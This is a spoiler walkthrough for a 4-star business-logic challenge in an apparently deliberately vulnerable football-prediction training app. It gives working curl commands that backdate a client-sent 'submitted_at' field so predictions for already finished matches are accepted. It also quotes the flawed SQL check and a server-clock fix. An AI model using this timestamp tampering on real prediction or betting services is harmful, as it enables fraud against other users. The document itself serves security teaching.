# Late run in behind (`fixtures-lock-bypass`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 4★ · **Category:** business-logic · **OWASP:** A06:2025 · **CWE:** CWE-807 (Reliance on Untrusted Inputs in a Security Decision), CWE-602 (Client-Side Enforcement of Server-Side Security)

## Goal

Save a prediction for a match after its kickoff. Best of all: for one whose result you already know.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`).

1. **Recon.** Log in, open *Predictions* and save one for an upcoming match with the network tab open:

   ```http
   PUT /api/predictions/214
   {"home_goals":2,"away_goals":1,"submitted_at":"2026-12-20T12:04:31.000Z"}
   ```

   The third field is the *season* time shown at the top of the page (also at `GET /api/season`), not the real time. The browser fills it in.

2. **Register a manager and pick a match that is already over.** The result and the kickoff are public:

   ```bash
   B=http://127.0.0.1:3000
   TOKEN=$(curl -s $B/api/auth/register -H 'Content-Type: application/json' \
     -d '{"username":"hindsight","email":"hindsight@example.test","password":"late-run-1"}' | jq -r .token)
   curl -s "$B/api/fixtures?status=finished&page_size=5" | jq -c '.items[] | {id, kickoff, home_goals, away_goals}'
   ```

3. **Try it honestly.** Without the extra field the server uses its own clock, and the lock works:

   ```bash
   curl -s -X PUT $B/api/predictions/<fixture> -H "Authorization: Bearer $TOKEN" \
     -H 'Content-Type: application/json' -d '{"home_goals":<home>,"away_goals":<away>}'
   # 409 PREDICTION_LOCKED
   ```

4. **Backdate it.** Send the real result and any time before that match's kickoff:

   ```bash
   curl -s -X PUT $B/api/predictions/<fixture> -H "Authorization: Bearer $TOKEN" \
     -H 'Content-Type: application/json' \
     -d '{"home_goals":<home>,"away_goals":<away>,"submitted_at":"2026-08-01T12:00:00Z"}'
   # {"id":…,"points":3,…}
   ```

   Three points, straight away. Repeat it for every finished match and you lead the leaderboard with a perfect season.

## Why it works

The vulnerable code is the `PUT` handler in `apps/api/src/routes/predictions.ts`:

```sql
-- VULN(fixtures-lock-bypass)
WHERE f.id = $2 AND f.kickoff > COALESCE($6::timestamptz /* submitted_at */, season_now($5::timestamptz))
```

The feature has a fair motive: someone who pressed the button at 20:59:58 shouldn't lose their prediction because the train went into a tunnel. But the only evidence of *when* they pressed it comes from the person who gains by lying about it. The server knows the real season time and never compares the two.

The check sits inside the SQL statement that writes the row, so there is no race to win. An atomic check doesn't help when one of the values being compared belongs to the attacker.

`DELETE /api/predictions/:fixtureId` uses the server's clock and can't be fooled this way.

The solve fires when a prediction is saved more than five minutes (season time) after the real kickoff. An ordinary slow request doesn't count.

## How to fix it

Decide with the server's clock only:

```sql
WHERE f.id = $2 AND f.status = 'scheduled' AND f.kickoff > season_now($5::timestamptz)
```

If late deliveries really must count:

- Allow a short, fixed grace period measured by the server (a few seconds), and never accept a write once a result exists.
- Or issue a signed, short-lived token when the form is opened, so the time in it was written by the server.
- Treat every client timestamp as a claim: fine for display or debugging, never for deciding a deadline. The same goes for prices, quantity limits and roles sent by the client.

## References

- CWE-807: Reliance on Untrusted Inputs in a Security Decision: <https://cwe.mitre.org/data/definitions/807.html>
- CWE-602: Client-Side Enforcement of Server-Side Security: <https://cwe.mitre.org/data/definitions/602.html>
- OWASP Top 10:2025: <https://owasp.org/Top10/2025/>
- PortSwigger Web Security Academy — Business logic vulnerabilities: <https://portswigger.net/web-security/logic-flaws>
